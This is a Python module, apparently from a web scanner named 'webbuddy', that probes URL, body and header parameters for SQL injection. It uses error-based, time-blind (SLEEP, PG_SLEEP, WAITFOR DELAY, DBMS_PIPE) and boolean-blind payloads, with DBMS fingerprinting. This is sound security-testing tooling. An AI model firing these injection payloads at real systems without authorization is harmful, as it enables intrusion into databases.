import difflib
import json
import os
import re
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 60
DELAY = 5

ERROR_PAYLOADS = [
    "'", "''", "' OR '1'='1", "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*",
    "admin'--", "' AND 1=2 UNION SELECT 1,2,3--",
    "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
    "1' ORDER BY 100--",
    "' AND ASCII(SUBSTRING((SELECT @@version),1,1))>0--",  # MySQL/MSSQL
    "'; SELECT pg_sleep(0); --",  # Postgres syntax probe
    "1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(99),1) AND '1'='1",  # Oracle syntax probe
]


def LoadErrorSignatures():
    # (dbms, regex) pairs from sqlmap's error list
    Path = os.path.join(os.path.dirname(__file__), "data", "sqlmap-errors.json")
    Pairs = []
    try:
        with open(Path, encoding="utf-8") as File:
            Data = json.load(File)
    except (OSError, json.JSONDecodeError):
        return Pairs
    for Dbms, Patterns in Data.items():
        for Pattern in Patterns:
            try:
                Pairs.append((Dbms, re.compile(Pattern)))
            except re.error:
                continue
    return Pairs


# (dbms, compiled-regex) pairs, applied case-sensitively
ERROR_SIGNATURES = LoadErrorSignatures()

TIME_PAYLOADS = [
    f" AND IF(1=1,SLEEP({DELAY}),0)-- -",  # MySQL
    f"' AND {DELAY}=(SELECT {DELAY} FROM PG_SLEEP({DELAY}))-- -",  # Postgres
    f"'; WAITFOR DELAY '0:0:{DELAY}'-- -",  # MSSQL
    f"' AND {DELAY}=DBMS_PIPE.RECEIVE_MESSAGE('a',{DELAY})-- -",  # Oracle
]
BOOL_TRUE = " AND 1=1-- -"
BOOL_FALSE = " AND 1=2-- -"


@Module(dependencies=["parameter-discovery"],
        description="Tests query/body/header positions for SQL injection: error-based (sqlmap's 31-DBMS signature set), boolean-blind and time-blind",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def SqliCheck(target, context):
    Positions = inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
    if not Positions:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {Pool.submit(CheckPosition, Position, context.rate): Position for Position in Positions}
        for Future in as_completed(Futures):
            Position = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(Key)
                Kind, Evidence = Hit
                Findings.append(Finding(f"SQL Injection ({Kind}): {Position.label}", Url, severity="critical",
                                        module="sql-injection", evidence=Evidence))
    return Findings


def CheckPosition(position, rate):
    # 1) Error-based; signatures fingerprint the DBMS
    Hit = ErrorBased(position, rate)
    if Hit:
        return Hit

    # One clean baseline, reused for both the time and boolean comparisons
    StartBase = time.time()
    Normal = position.Send(http, position.value, timeout=DELAY + 8, rate=rate)
    BaselineTime = time.time() - StartBase

    # 2) Time-based blind; stop at the first engine that delays
    for TruePayload in TIME_PAYLOADS:
        StartTrue = time.time()
        position.Send(http, position.value + TruePayload, timeout=DELAY + 8, rate=rate)
        TrueTime = time.time() - StartTrue
        if TrueTime - BaselineTime > DELAY * 0.7:
            return ("time-blind", f"Time payload {TruePayload!r} in {position.label} delayed response by "
                                  f"{TrueTime - BaselineTime:.1f}s vs {BaselineTime:.1f}s baseline")

    # 3) Boolean-based blind
    ResponseTrue = position.Send(http, position.value + BOOL_TRUE, timeout=8, rate=rate)
    ResponseFalse = position.Send(http, position.value + BOOL_FALSE, timeout=8, rate=rate)
    if Normal.status and ResponseTrue.status and ResponseFalse.status:
        SimTrue = difflib.SequenceMatcher(None, Normal.text, ResponseTrue.text).ratio()
        SimFalse = difflib.SequenceMatcher(None, ResponseTrue.text, ResponseFalse.text).ratio()
        if SimTrue > 0.98 and SimFalse < 0.90:
            return ("boolean-blind", f"AND 1=1 in {position.label} matches baseline ({SimTrue:.2f}) "
                                     f"but AND 1=2 diverges ({SimFalse:.2f})")
    return None


def ErrorBased(position, rate):
    # First DBMS error signature hit confirms and fingerprints
    with ThreadPoolExecutor(max_workers=min(len(ERROR_PAYLOADS), 10)) as Pool:
        Futures = {Pool.submit(position.Send, http, position.value + ErrorPayload, 8, rate): ErrorPayload for ErrorPayload in ERROR_PAYLOADS}
        for Future in as_completed(Futures):
            Payload = Futures[Future]
            try:
                Response = Future.result()
            except Exception:
                continue
            if not Response.status:
                continue
            for Dbms, Signature in ERROR_SIGNATURES:
                if Signature.search(Response.text):
                    return ("error-based", f"Payload {Payload!r} in {position.label} triggered a {Dbms} "
                                           f"error signature ({Signature.pattern!r})")
    return None


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
